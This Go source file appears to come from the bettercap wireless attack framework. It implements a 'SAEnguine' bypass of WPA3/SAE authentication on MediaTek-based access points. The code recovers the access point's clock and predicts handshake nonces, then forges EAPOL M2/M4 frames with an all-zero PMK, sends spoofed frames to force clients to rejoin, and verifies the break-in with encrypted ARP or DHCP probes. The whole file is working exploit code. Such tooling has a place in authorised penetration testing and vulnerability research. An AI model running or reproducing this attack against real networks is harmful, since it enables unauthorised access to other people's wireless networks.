//go:build linux

package wifi

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"fmt"
	"math"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/modules/wifi/wpa"
)

type saenguineOptions struct {
	primer           string
	arpSender        []byte
	arpTarget        []byte
	useARP           bool
	dhcp             bool
	ping             bool
	hold             int
	victim           net.HardwareAddr
	clockJoin        bool
	bootToBSS        float64
	clockWindow      int
	clockTimeout     time.Duration
	retries          int
	burst            int
	maxCandidates    int
	predictWindow    int
	retryPhases      int
	retryInterval    time.Duration
	phaseGuard       time.Duration
	m4Delay          time.Duration
	probeDelay       time.Duration
	pipeline         int
	probeRepeats     int
	probeTimeout     time.Duration
	reprobeLags      []int
	startSettle      time.Duration
	startRepeats     int
	startGap         time.Duration
	startDelay       time.Duration
	dhcpHostname     string
	dhcpTimeout      time.Duration
	dhcpRetries      int
	fourAddressCount int
	fourAddressGap   time.Duration
	holdInterval     time.Duration
	jiffiesBits      int
	hz               float64
	initialJiffies   uint64
	silent           bool
}

func defaultSaenguineOptions() *saenguineOptions {
	return &saenguineOptions{
		primer:           "auto",
		dhcp:             true,
		ping:             true,
		bootToBSS:        wpa.MTKBootToBSS(),
		clockWindow:      wpa.MTKClockWindow(),
		clockTimeout:     15 * time.Second,
		retries:          4,
		burst:            128,
		maxCandidates:    4 * 5 * 128,
		predictWindow:    40,
		retryPhases:      5,
		retryInterval:    time.Second,
		phaseGuard:       80 * time.Millisecond,
		m4Delay:          5 * time.Millisecond,
		probeDelay:       2 * time.Millisecond,
		pipeline:         8,
		probeRepeats:     2,
		probeTimeout:     600 * time.Millisecond,
		reprobeLags:      []int{1, 3},
		startSettle:      500 * time.Millisecond,
		startRepeats:     2,
		startGap:         50 * time.Millisecond,
		startDelay:       time.Millisecond,
		dhcpHostname:     "bettercap-saenguine",
		dhcpTimeout:      2 * time.Second,
		dhcpRetries:      3,
		fourAddressCount: 3,
		fourAddressGap:   500 * time.Millisecond,
		holdInterval:     2 * time.Second,
		jiffiesBits:      64,
		hz:               float64(wpa.MTKHZ()),
		initialJiffies:   wpa.MTKInitialJiffies(),
	}
}

var (
	saenguineLLCData = []byte{0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00}
	saenguineLLCARP  = []byte{0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x08, 0x06}
	saenguineLLCIP   = []byte{0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x08, 0x00}
	saenguineBcast   = []byte{0xff, 0xff, 0xff, 0xff, 0xff, 0xff}
)

type saenguineBypass struct {
	mod    *WiFiModule
	ctx    context.Context
	link   *saenguineLink
	target *saenguineTarget
	opts   *saenguineOptions
	bssid  []byte
	sta    []byte
	ssid   []byte
	zero6  []byte
	zero32 []byte
	mode   string
	r2     []byte
	r3     []byte
	seq    uint16
}

func (b *saenguineBypass) nextSeq() uint16 {
	b.seq = (b.seq + 1) & 0xfff
	return b.seq
}

func (b *saenguineBypass) logf(format string, args ...any) {
	if b.opts.silent {
		b.mod.Debug("saenguine: "+format, args...)
	} else {
		b.mod.Info("saenguine: "+format, args...)
	}
}

func (b *saenguineBypass) openAuth(timeout time.Duration) (uint16, bool) {
	seq := b.nextSeq()
	frame := wpa.BuildAuthFrame(b.bssid, b.sta, 0, 1, 0, nil, seq)
	sentAt := time.Now()
	if err := b.link.send(frame); err != nil {
		return 0, false
	}
	b.mod.Debug("saenguine openAuth sent from %s to %s seq %d", net.HardwareAddr(b.sta), net.HardwareAddr(b.bssid), seq)
	var status uint16
	found, ok := b.link.waitFor(timeout, func(rx saenguineRx) bool {
		if rx.at.Before(sentAt) || len(rx.frame) < 30 {
			return false
		}
		if !bytes.Equal(rx.frame[4:10], b.sta) || !bytes.Equal(rx.frame[10:16], b.bssid) {
			return false
		}
		fields, ok := wpa.ParseAuthFields(rx.frame)
		if !ok {
			return false
		}
		status = fields.Status
		return true
	})
	_ = found
	if !ok {
		b.mod.Debug("saenguine openAuth no response from %s", net.HardwareAddr(b.bssid))
	} else {
		b.mod.Debug("saenguine openAuth response status=%d", status)
	}
	return status, ok
}

func (b *saenguineBypass) associate(elements []byte, wantSuccess bool, timeout time.Duration) (uint16, uint16, bool) {
	seq := b.nextSeq()
	frame := wpa.BuildAssocRequestRaw(b.bssid, b.sta, b.ssid, elements, 0x1431, 10, seq)
	sentAt := time.Now()
	if err := b.link.send(frame); err != nil {
		return 0, 0, false
	}
	b.mod.Debug("saenguine associate sent from %s to %s wantSuccess=%v", net.HardwareAddr(b.sta), net.HardwareAddr(b.bssid), wantSuccess)
	deadline := sentAt.Add(timeout)
	var lastStatus, lastAID uint16
	got := false
	for {
		left := time.Until(deadline)
		if left <= 0 {
			break
		}
		rx, ok := b.link.recv(left)
		if !ok {
			break
		}
		if rx.at.Before(sentAt) || len(rx.frame) < 30 {
			continue
		}
		if !bytes.Equal(rx.frame[4:10], b.sta) || !bytes.Equal(rx.frame[10:16], b.bssid) {
			continue
		}
		status, aid, ok := wpa.ParseAssocRespFields(rx.frame)
		if !ok {
			continue
		}
		lastStatus, lastAID, got = status, aid, true
		if !wantSuccess || status == 0 {
			return status, aid, true
		}
	}
	b.mod.Debug("saenguine associate result status=%d aid=%d got=%v", lastStatus, lastAID, got)
	return lastStatus, lastAID, got
}

func (b *saenguineBypass) waitM1(timeout time.Duration) (wpa.MtkEAPOLKey, time.Time, bool) {
	var key wpa.MtkEAPOLKey
	var at time.Time
	_, ok := b.link.waitFor(timeout, func(rx saenguineRx) bool {
		if len(rx.frame) < 24 || !bytes.Equal(rx.frame[10:16], b.bssid) {
			return false
		}
		k, ok := wpa.ParseEAPOLKeyFromFrame(rx.frame)
		if !ok || k.Info&0x0188 != 0x0088 {
			return false
		}
		key = k
		at = rx.at
		return true
	})
	return key, at, ok
}

func (b *saenguineBypass) forceClientRejoin() int {
	ap, ok := b.mod.Session.WiFi.Get(b.target.bssid.String())
	if !ok {
		return 0
	}
	kicked := 0
	for _, client := range ap.Clients() {
		mac, err := net.ParseMAC(client.BSSID())
		if err != nil || len(mac) != 6 || bytes.Equal(mac, b.sta) || bytes.Equal(mac, b.bssid) {
			continue
		}
		frame := wpa.BuildAuthFrame(b.bssid, mac, 1, 1, 0, nil, b.nextSeq())
		if err := b.link.send(frame); err == nil {
			kicked++
			b.logf("sent spoofed authentication frame to trigger rejoin of client %s", mac)
			time.Sleep(100 * time.Millisecond)
		}
	}
	return kicked
}

func (b *saenguineBypass) clockJoin() (wpa.MtkEAPOLKey, time.Time, bool) {
	b.logf("actively associating as PSK station %s to obtain a clock M1", net.HardwareAddr(b.sta))
	b.openAuth(time.Second)
	elements := append(wpa.BuildRSNIECaps([]byte{wpa.AKMPSK}, 0), wpa.MTKTail()...)
	status, aid, got := b.associate(elements, true, 1500*time.Millisecond)
	if !got {
		b.logf("clock donor association: no response")
		return wpa.MtkEAPOLKey{}, time.Time{}, false
	}
	b.logf("clock donor association: status %d AID %d", status, aid)
	m1, at, ok := b.waitM1(2 * time.Second)
	_ = b.link.send(wpa.BuildDeauthFrame(b.bssid, b.sta, 3, b.nextSeq()))
	if ok {
		return m1, at, true
	}
	return wpa.MtkEAPOLKey{}, time.Time{}, false
}

func (b *saenguineBypass) recoverClock() (int64, string, error) {
	clockBSSID := b.bssid
	correction := int64(0)
	clockSource := "beacon TSF"
	opts := b.opts

	var m1 wpa.MtkEAPOLKey
	var m1At time.Time
	gotM1 := false

	initialWait := time.Second
	if opts.clockTimeout < initialWait {
		initialWait = opts.clockTimeout
	}
	if opts.clockTimeout > 0 {
		m1, m1At, gotM1 = b.waitM1(initialWait)
	}
	if !gotM1 && (b.mode != "sae" || opts.clockJoin) {
		for clockAttempt := 0; clockAttempt < 4 && !gotM1; clockAttempt++ {
			if k, at, ok := b.clockJoin(); ok {
				m1, m1At, gotM1 = k, at, true
				break
			}
			if clockAttempt+1 < 4 {
				b.logf("clock donor association attempt %d failed; retrying", clockAttempt+1)
				if !b.sleepCtx(1500 * time.Millisecond) {
					return 0, clockSource, b.ctx.Err()
				}
			}
		}
	}
	if !gotM1 && b.mode == "sae" && opts.clockTimeout > 0 {
		if kicked := b.forceClientRejoin(); kicked > 0 {
			b.logf("waiting for a rejoin M1 after triggering %d client(s)", kicked)
			m1, m1At, gotM1 = b.waitM1(opts.clockTimeout)
		}
	}

	if gotM1 {
		b.logf("ordinary M1 on %s, ANonce %x; searching GenRandom tick candidates",
			net.HardwareAddr(clockBSSID), m1.Nonce)
		start := time.Now()
		hzCandidates := []float64{opts.hz}
		for _, h := range []float64{1000, 100, 500} {
			if h != opts.hz {
				hzCandidates = append(hzCandidates, h)
			}
		}
		windowSeconds := float64(opts.clockWindow) / float64(wpa.MTKHZ())
		var foundTick uint64
		var foundSlip int
		var foundHz float64
		var centre uint64
		found := false
		for _, includeSlips := range []bool{false, true} {
			for _, hz := range hzCandidates {
				c, ok := b.link.estimateTick(m1At, clockBSSID, opts.jiffiesBits, hz, opts.initialJiffies, opts.bootToBSS)
				if !ok {
					continue
				}
				win := int(windowSeconds * hz)
				if win < 1 {
					win = 1
				}
				b.logf("clock: searching %.0f Hz around tick %d (±%d ticks)%s", hz, c, win, map[bool]string{true: " plus slips", false: ""}[includeSlips])
				ft, fs, ok := wpa.MTKFindClock(clockBSSID, m1.Nonce, c, win, includeSlips, opts.jiffiesBits, 0)
				if ok {
					found = true
					foundTick, foundSlip, foundHz, centre = ft, fs, hz, c
					break
				}
				if includeSlips {
					break
				}
			}
			if found {
				break
			}
		}
		if found {
			opts.hz = foundHz
			correction = int64(foundTick) - int64(centre)
			clockSource = "ordinary M1"
			b.logf("clock recovered: tick %d slip %d hz %.0f correction %+d ticks in %.2fs", foundTick, foundSlip, foundHz, correction, time.Since(start).Seconds())
		} else {
			b.logf("clock: no GenRandom match in the searched tick range; using the coarse clock only (tune wifi.saenguine.boot_to_bss if the nonce prediction misses)")
		}
	} else {
		b.logf("clock: no ordinary M1 seen; using the coarse clock only (tune wifi.saenguine.boot_to_bss if the nonce prediction misses)")
	}

	if _, ok := b.link.estimateTick(time.Now(), clockBSSID, opts.jiffiesBits, opts.hz, opts.initialJiffies, opts.bootToBSS); !ok {
		return 0, clockSource, errors.New("no clock source: no beacon received and no ordinary M1")
	}
	b.logf("clock source: %s", clockSource)
	return correction, clockSource, nil
}

type saenguineProbeKind int

const (
	probeKindARP saenguineProbeKind = iota
	probeKindDHCP
)

type saenguineProbePlan struct {
	kind     saenguineProbeKind
	senderIP []byte
	targetIP []byte
	dhcpXID  uint32
	hostname []byte
}

func (b *saenguineBypass) newProbePlan() (*saenguineProbePlan, error) {
	if b.opts.useARP {
		return &saenguineProbePlan{
			kind:     probeKindARP,
			senderIP: append([]byte(nil), b.opts.arpSender...),
			targetIP: append([]byte(nil), b.opts.arpTarget...),
		}, nil
	}
	var raw [4]byte
	if _, err := rand.Read(raw[:]); err != nil {
		return nil, err
	}
	return &saenguineProbePlan{
		kind:     probeKindDHCP,
		dhcpXID:  binary.BigEndian.Uint32(raw[:]),
		hostname: []byte(b.opts.dhcpHostname),
	}, nil
}

func (b *saenguineBypass) buildProbeFrame(plan *saenguineProbePlan, tk []byte, pn uint64, seq uint16, probeIndex int) ([]byte, error) {
	var plain []byte
	if plan.kind == probeKindARP {
		plain = append(append([]byte{}, saenguineLLCARP...), wpa.ARPPayload(b.sta, plan.senderIP, plan.targetIP)...)
	} else {
		payload := wpa.BuildDHCPPacket(b.sta, plan.dhcpXID, 1, nil, nil, plan.hostname)
		ip := wpa.BuildIPv4UDPPacket([]byte{0, 0, 0, 0}, []byte{255, 255, 255, 255}, 68, 67, payload, uint16(plan.dhcpXID)+uint16(probeIndex))
		plain = append(append([]byte{}, saenguineLLCIP...), ip...)
	}
	header := wpa.BuildProtectedDataHeader(b.bssid, b.sta, saenguineBcast, seq)
	return wpa.CCMPEncrypt(tk, header, plain, pn, 0)
}

type saenguineCandidate struct {
	tick   uint64
	slip   int
	m2     []byte
	m4     []byte
	probes [][]byte
	tk     []byte
}

func (b *saenguineBypass) prepareCandidate(cand wpa.MTKCandidate, replay uint64, plan *saenguineProbePlan) (*saenguineCandidate, error) {
	snonce := make([]byte, 32)
	if _, err := rand.Read(snonce); err != nil {
		return nil, err
	}
	ptk := wpa.DerivePTKSHA256(b.zero32, net.HardwareAddr(b.zero6), net.HardwareAddr(b.zero6), cand.Nonce[:], snonce, 16)
	eapM2, err := wpa.BuildEAPOLM2Raw(replay, snonce, b.r3, ptk.KCK[:])
	if err != nil {
		return nil, err
	}
	m2 := wpa.BuildDataToAP(b.bssid, b.sta, b.bssid, 0x888e, eapM2, b.nextSeq())
	eapM4, err := wpa.BuildEAPOLM4Raw(replay+1, ptk.KCK[:])
	if err != nil {
		return nil, err
	}
	m4 := wpa.BuildDataToAP(b.bssid, b.sta, b.bssid, 0x888e, eapM4, b.nextSeq())
	tk := append([]byte(nil), ptk.TK[:]...)
	probes := make([][]byte, 0, b.opts.probeRepeats)
	for i := 0; i < b.opts.probeRepeats; i++ {
		frame, err := b.buildProbeFrame(plan, tk, uint64(i+1), b.nextSeq(), i)
		if err != nil {
			return nil, err
		}
		probes = append(probes, frame)
	}
	return &saenguineCandidate{tick: cand.Tick, slip: cand.Slip, m2: m2, m4: m4, probes: probes, tk: tk}, nil
}

type saenguineProbeEntry struct {
	deadline time.Time
	tick     uint64
	slip     int
	tk       []byte
	pn       uint64
	expired  bool
}

type saenguineTracker struct {
	b             *saenguineBypass
	plan          *saenguineProbePlan
	timeout       time.Duration
	pending       []*saenguineProbeEntry
	hit           *saenguineProbeEntry
	hitPlain      []byte
	hitARP        *wpa.MTKARP
	hitOffer      *wpa.MTKDHCP
	hitGatewayMAC []byte
	hitSenderIP   []byte
	hitTargetIP   []byte
	protected     int
	decrypts      int
	validReplies  int
	expired       int
}

func newSaenguineTracker(b *saenguineBypass, plan *saenguineProbePlan) *saenguineTracker {
	return &saenguineTracker{b: b, plan: plan, timeout: b.opts.probeTimeout}
}

func (t *saenguineTracker) add(tick uint64, slip int, tk []byte) *saenguineProbeEntry {
	entry := &saenguineProbeEntry{tick: tick, slip: slip, tk: append([]byte(nil), tk...)}
	t.pending = append(t.pending, entry)
	return entry
}

func (t *saenguineTracker) revive(entries []*saenguineProbeEntry) {
	for _, entry := range entries {
		if entry.expired {
			entry.expired = false
			t.pending = append(t.pending, entry)
		}
	}
}

func (t *saenguineTracker) markSent(entries []*saenguineProbeEntry) {
	deadline := time.Now().Add(t.timeout)
	for _, entry := range entries {
		entry.deadline = deadline
	}
}

func (t *saenguineTracker) expire() {
	now := time.Now()
	keep := make([]*saenguineProbeEntry, 0, len(t.pending))
	for _, entry := range t.pending {
		if entry.deadline.IsZero() || entry.deadline.After(now) {
			keep = append(keep, entry)
		} else {
			t.expired++
			entry.expired = true
		}
	}
	t.pending = keep
}

func anyNonZero(b []byte) bool {
	for _, v := range b {
		if v != 0 {
			return true
		}
	}
	return false
}

func (t *saenguineTracker) checkPlain(entry *saenguineProbeEntry, frame []byte, plain []byte) bool {
	if t.plan.kind == probeKindARP {
		if !wpa.ValidARPReply(plain, t.plan.senderIP, t.plan.targetIP) {
			return false
		}
		arp, _ := wpa.ParseARP(plain)
		t.validReplies++
		t.hit = entry
		t.hitPlain = plain
		t.hitARP = arp
		t.hitSenderIP = append([]byte(nil), t.plan.senderIP...)
		t.hitTargetIP = append([]byte(nil), t.plan.targetIP...)
		if arp != nil {
			t.hitGatewayMAC = append([]byte(nil), arp.SHA...)
		}
		return true
	}
	dhcp, ok := wpa.ParseDHCP(plain)
	if !ok || dhcp.XID != t.plan.dhcpXID || dhcp.Type != 2 || !bytes.Equal(dhcp.Chaddr, t.b.sta) || !anyNonZero(dhcp.Yiaddr) {
		return false
	}
	t.validReplies++
	t.hit = entry
	t.hitPlain = plain
	t.hitOffer = dhcp
	t.hitSenderIP = append([]byte(nil), dhcp.Yiaddr...)
	if len(dhcp.Router) >= 4 && anyNonZero(dhcp.Router) {
		t.hitTargetIP = append([]byte(nil), dhcp.Router...)
	} else if len(dhcp.Server) >= 4 && anyNonZero(dhcp.Server) {
		t.hitTargetIP = append([]byte(nil), dhcp.Server...)
	} else {
		t.hitTargetIP = append([]byte(nil), dhcp.SrcIP...)
	}
	if len(frame) >= 22 {
		t.hitGatewayMAC = append([]byte(nil), frame[16:22]...)
	}
	return true
}

func (t *saenguineTracker) poll(wait time.Duration) *saenguineProbeEntry {
	t.expire()
	if len(t.pending) == 0 {
		return nil
	}
	deadline := time.Now().Add(wait)
	for {
		left := time.Until(deadline)
		if left <= 0 {
			break
		}
		rx, ok := t.b.link.recv(left)
		if !ok {
			break
		}
		if len(rx.frame) < 24 || !bytes.Equal(rx.frame[4:10], t.b.sta) || !bytes.Equal(rx.frame[10:16], t.b.bssid) || !wpa.IsProtectedDataFrame(rx.frame) {
			continue
		}
		t.protected++
		for _, entry := range t.pending {
			t.decrypts++
			plain := wpa.CCMPDecrypt(entry.tk, rx.frame)
			if plain == nil {
				continue
			}
			if t.checkPlain(entry, rx.frame, plain) {
				return entry
			}
		}
	}
	t.expire()
	return nil
}

func (t *saenguineTracker) drain() *saenguineProbeEntry {
	keep := make([]*saenguineProbeEntry, 0, len(t.pending))
	for _, entry := range t.pending {
		if !entry.deadline.IsZero() {
			keep = append(keep, entry)
		}
	}
	t.pending = keep
	for len(t.pending) > 0 {
		if found := t.poll(10 * time.Millisecond); found != nil {
			return found
		}
		t.expire()
	}
	return nil
}

func (b *saenguineBypass) reprobe(tracker *saenguineTracker, groups [][]*saenguineProbeEntry, lags []int, plan *saenguineProbePlan) error {
	var entries []*saenguineProbeEntry
	for _, lag := range lags {
		if lag >= 0 && lag < len(groups) {
			entries = append(entries, groups[len(groups)-1-lag]...)
		}
	}
	if len(entries) == 0 {
		return nil
	}
	frames := make([][]byte, 0, len(entries))
	for _, entry := range entries {
		entry.pn++
		frame, err := b.buildProbeFrame(plan, entry.tk, entry.pn, b.nextSeq(), int(entry.pn))
		if err != nil {
			return err
		}
		frames = append(frames, frame)
	}
	tracker.revive(entries)
	if err := b.link.sendMany(frames, 200*time.Microsecond); err != nil {
		return err
	}
	tracker.markSent(entries)
	return nil
}

func slipOffsetFor(attempt, phase, phases int) int {
	index := (attempt-1)*phases + phase
	if index == 0 {
		return 0
	}
	step := (index + 1) / 2
	if index&1 == 1 {
		return -step
	}
	return step
}

func (b *saenguineBypass) sleepCtx(d time.Duration) bool {
	if d <= 0 {
		return true
	}
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-b.ctx.Done():
		return false
	case <-timer.C:
		return true
	}
}

func (b *saenguineBypass) run() error {
	defer func() {
		_ = b.link.send(wpa.BuildDeauthFrame(b.bssid, b.sta, 3, b.nextSeq()))
	}()
	opts := b.opts
	correction, clockSource, err := b.recoverClock()
	if err != nil {
		return err
	}

	attempt := 0
	totalSent := 0
	var mask uint64 = math.MaxUint64
	if opts.jiffiesBits == 32 {
		mask = 0xffffffff
	}
	for attempt < opts.retries && totalSent < opts.maxCandidates {
		select {
		case <-b.ctx.Done():
			return b.ctx.Err()
		default:
		}
		attempt++
		plan, err := b.newProbePlan()
		if err != nil {
			return err
		}
		if plan.kind == probeKindARP {
			b.logf("attempt %d: ARP confirmation probe %s -> %s", attempt, ipString(plan.senderIP), ipString(plan.targetIP))
		} else {
			b.logf("attempt %d: DHCP discover confirmation probe (xid %08x)", attempt, plan.dhcpXID)
		}

		_ = b.link.send(wpa.BuildDeauthFrame(b.bssid, b.sta, 3, b.nextSeq()))
		b.sleepCtx(50 * time.Millisecond)

		primerStatus, primerAID, primerGot := b.openAuthAndAssociate(b.r2, false)
		if !primerGot || primerStatus == 0 {
			b.logf("attempt %d: residue-leaving association was not refused (response status=%d ignored=%v); resetting", attempt, primerStatus, primerAID)
			continue
		}
		b.logf("primer association refused as expected with status %d", primerStatus)

		elements := append(append([]byte{}, b.r3...), wpa.MTKWSCLong()...)
		_ = primerAID
		status, aid, got := b.associate(elements, true, 1500*time.Millisecond)
		if !got || status != 0 {
			b.logf("attempt %d: WPS-element association was not accepted (status=%d got=%v)", attempt, status, got)
			continue
		}
		b.logf("WPS-element association accepted (status %d AID %d)", status, aid)

		if !b.sleepCtx(opts.startSettle) {
			return b.ctx.Err()
		}
		t0 := time.Now()
		for startNo := 0; startNo < opts.startRepeats; startNo++ {
			t0 = time.Now()
			if err := b.link.send(wpa.BuildEAPOLStart(b.bssid, b.sta, b.nextSeq())); err != nil {
				return err
			}
			if startNo+1 < opts.startRepeats {
				if !b.sleepCtx(opts.startGap) {
					return b.ctx.Err()
				}
			}
		}
		deauthMark := b.link.deauthMark(b.sta)
		centre, ok := b.link.estimateTick(t0.Add(opts.startDelay), b.bssid, opts.jiffiesBits, opts.hz, opts.initialJiffies, opts.bootToBSS)
		if !ok {
			return errors.New("lost the beacon clock during the attempt")
		}
		centre = uint64(int64(centre)+correction) & mask
		tracker := newSaenguineTracker(b, plan)
		groups := make([][]*saenguineProbeEntry, 0, opts.retryPhases)

		var found *saenguineProbeEntry
		foundPhase := -1

		for phase := 0; phase < opts.retryPhases; phase++ {
			if totalSent >= opts.maxCandidates {
				break
			}
			phaseTarget := t0.Add(time.Duration(phase)*opts.retryInterval + 0)
			if phase > 0 {
				phaseTarget = phaseTarget.Add(opts.phaseGuard)
			}
			if wait := time.Until(phaseTarget); wait > 0 {
				if !b.sleepCtx(wait) {
					return b.ctx.Err()
				}
			}
			phaseEnd := t0.Add(time.Duration(phase+1) * opts.retryInterval)
			if !time.Now().Before(phaseEnd.Add(-10 * time.Millisecond)) {
				b.logf("attempt %d phase %d: skipped; previous phase overran nonce window", attempt, phase+1)
				continue
			}
			phaseStarted := time.Now()
			phaseCentre := (centre + uint64(math.Round(float64(phase)*opts.retryInterval.Seconds()*opts.hz))) & mask
			slipOffset := slipOffsetFor(attempt, phase, opts.retryPhases)
			slipTick := (phaseCentre + uint64(int64(slipOffset))) & mask
			limit := opts.burst
			if opts.maxCandidates-totalSent < limit {
				limit = opts.maxCandidates - totalSent
			}
			candidates := wpa.MTKNonceCandidates(b.zero6, phaseCentre, opts.predictWindow, true, limit, opts.jiffiesBits, &slipTick)
			if len(candidates) == 0 {
				break
			}
			prepared := make([]*saenguineCandidate, 0, len(candidates))
			for _, cand := range candidates {
				c, err := b.prepareCandidate(cand, uint64(phase+1), plan)
				if err != nil {
					return err
				}
				prepared = append(prepared, c)
			}
			statsBeforeProtected, statsBeforeDecrypts := tracker.protected, tracker.decrypts
			sentThisPhase := 0
			deauthSeen := false
			b.logf("attempt %d phase %d/%d: replay M2 %d M4 %d; tick centre %d; %d candidates", attempt, phase+1, opts.retryPhases, phase+1, phase+2, phaseCentre, len(prepared))
			for base := 0; base < len(prepared); base += opts.pipeline {
				if b.ctx.Err() != nil {
					return b.ctx.Err()
				}
				if !time.Now().Before(phaseEnd.Add(-5 * time.Millisecond)) {
					b.logf("attempt %d phase %d: stopping at nonce boundary", attempt, phase+1)
					break
				}
				end := base + opts.pipeline
				if end > len(prepared) {
					end = len(prepared)
				}
				group := prepared[base:end]
				entries := make([]*saenguineProbeEntry, len(group))
				for i, cand := range group {
					entries[i] = tracker.add(cand.tick, cand.slip, cand.tk)
				}
				m2s := make([][]byte, len(group))
				m4s := make([][]byte, len(group))
				probes := make([][]byte, 0, len(group)*opts.probeRepeats)
				for i, cand := range group {
					m2s[i] = cand.m2
					m4s[i] = cand.m4
					probes = append(probes, cand.probes...)
				}
				if err := b.link.sendMany(m2s, 200*time.Microsecond); err != nil {
					return err
				}
				if !b.sleepCtx(opts.m4Delay) {
					return b.ctx.Err()
				}
				if err := b.link.sendMany(m4s, 200*time.Microsecond); err != nil {
					return err
				}
				if !b.sleepCtx(opts.probeDelay) {
					return b.ctx.Err()
				}
				if err := b.link.sendMany(probes, 200*time.Microsecond); err != nil {
					return err
				}
				for i, entry := range entries {
					_ = i
					entry.pn = uint64(len(group[i].probes))
				}
				tracker.markSent(entries)
				groups = append(groups, entries)
				if err := b.reprobe(tracker, groups, opts.reprobeLags, plan); err != nil {
					return err
				}
				sentThisPhase += len(group)
				totalSent += len(group)
				if found = tracker.poll(time.Millisecond); found != nil {
					foundPhase = phase
					break
				}
				if b.link.deauthMark(b.sta) != deauthMark {
					deauthSeen = true
					break
				}
			}
			elapsed := time.Since(phaseStarted)
			b.logf("attempt %d phase %d: sent %d/%d candidates in %.3fs; tracker protected=%d decrypts=%d expired=%d pending=%d",
				attempt, phase+1, sentThisPhase, len(prepared), elapsed.Seconds(),
				tracker.protected-statsBeforeProtected, tracker.decrypts-statsBeforeDecrypts,
				tracker.expired, len(tracker.pending))
			if found != nil {
				break
			}
			if deauthSeen {
				b.logf("access point deauthenticated the station; stopping the attempt")
				break
			}
			if phase+1 < opts.retryPhases {
				nextPhase := t0.Add(time.Duration(phase+1)*opts.retryInterval + opts.phaseGuard)
				for {
					if b.link.deauthMark(b.sta) != deauthMark {
						deauthSeen = true
						break
					}
					left := time.Until(nextPhase)
					if left <= 0 {
						break
					}
					pollWait := left
					if pollWait > 10*time.Millisecond {
						pollWait = 10 * time.Millisecond
					}
					if found = tracker.poll(pollWait); found != nil {
						foundPhase = phase
						break
					}
				}
				if deauthSeen {
					b.logf("access point deauthenticated the station; stopping the attempt")
					break
				}
			} else {
				for i := 0; i < 2; i++ {
					if found = tracker.poll(100 * time.Millisecond); found != nil {
						break
					}
					maxLag := 0
					for _, lag := range opts.reprobeLags {
						if lag > maxLag {
							maxLag = lag
						}
					}
					lags := make([]int, 0, maxLag+1)
					for l := 0; l <= maxLag; l++ {
						lags = append(lags, l)
					}
					if err := b.reprobe(tracker, groups, lags, plan); err != nil {
						return err
					}
				}
				if found == nil {
					if found = tracker.drain(); found != nil {
						foundPhase = phase
					}
				}
				if found != nil {
					foundPhase = phase
				}
			}
			if found != nil {
				break
			}
		}
		if found == nil {
			continue
		}

		b.logf("RESULT: handshake COMPLETED with PMK = 0^32 and zero addresses; candidate tick %d slip %d in nonce phase %d; confirmation verified (clock: %s)",
			found.tick, found.slip, foundPhase+1, clockSource)
		if plan.kind == probeKindARP {
			b.logf("encrypted ARP reply verified from %s (gateway MAC %s)", ipString(tracker.hitTargetIP), net.HardwareAddr(tracker.hitGatewayMAC))
		} else {
			b.logf("encrypted DHCP offer verified: %s from %s", ipString(tracker.hitSenderIP), ipString(tracker.hitTargetIP))
		}

		session := b.newSession(found, tracker, plan)
		if err := session.run(); err != nil {
			return err
		}
		return nil
	}
	b.logf("RESULT: AP is not vulnerable to SAEnguine attack; no candidate produced a valid encrypted confirmation reply (if DHCP is unavailable, set wifi.saenguine.arp 'sender_ip target_ip')")
	return nil
}

func (b *saenguineBypass) openAuthAndAssociate(primer []byte, wantSuccess bool) (uint16, uint16, bool) {
	b.openAuth(time.Second)
	status, aid, got := b.associate(primer, wantSuccess, 1500*time.Millisecond)
	return status, aid, got
}

func (mod *WiFiModule) runSaenguineBypass(parent context.Context, target *saenguineTarget, opts *saenguineOptions) error {
	link, err := mod.openSaenguineLink(parent, target)
	if err != nil {
		return err
	}
	defer link.close()

	mode := opts.primer
	if mode == "" || mode == "auto" {
		mode = target.mode
	}
	switch mode {
	case "sae", "mixed", "wpa2":
	default:
		return fmt.Errorf("unknown primer mode %q", mode)
	}

	sta := append([]byte(nil), mod.iface.HW...)
	if len(sta) != 6 {
		return errors.New("invalid station address")
	}
	zero6 := make([]byte, 6)
	zero32 := make([]byte, 32)
	primerAKMs := []byte{wpa.AKMSAE}
	if mode == "mixed" || mode == "wpa2" {
		primerAKMs = []byte{wpa.AKMPSK, wpa.AKMSAE}
	}
	r2 := wpa.BuildRSNIECaps(primerAKMs, 0)
	r3 := wpa.BuildRSNIECaps([]byte{wpa.AKMSAE}, wpa.PmfRequired)

	b := &saenguineBypass{
		mod:    mod,
		ctx:    parent,
		link:   link,
		target: target,
		opts:   opts,
		bssid:  append([]byte(nil), target.bssid...),
		sta:    sta,
		ssid:   []byte(target.ssid),
		zero6:  zero6,
		zero32: zero32,
		mode:   mode,
		r2:     r2,
		r3:     r3,
		seq:    0x0ff,
	}
	b.logf("target %s (%s) mode=%s channel=%d station=%s", target.ssid, net.HardwareAddr(target.bssid), mode, target.channel, net.HardwareAddr(sta))
	return b.run()
}
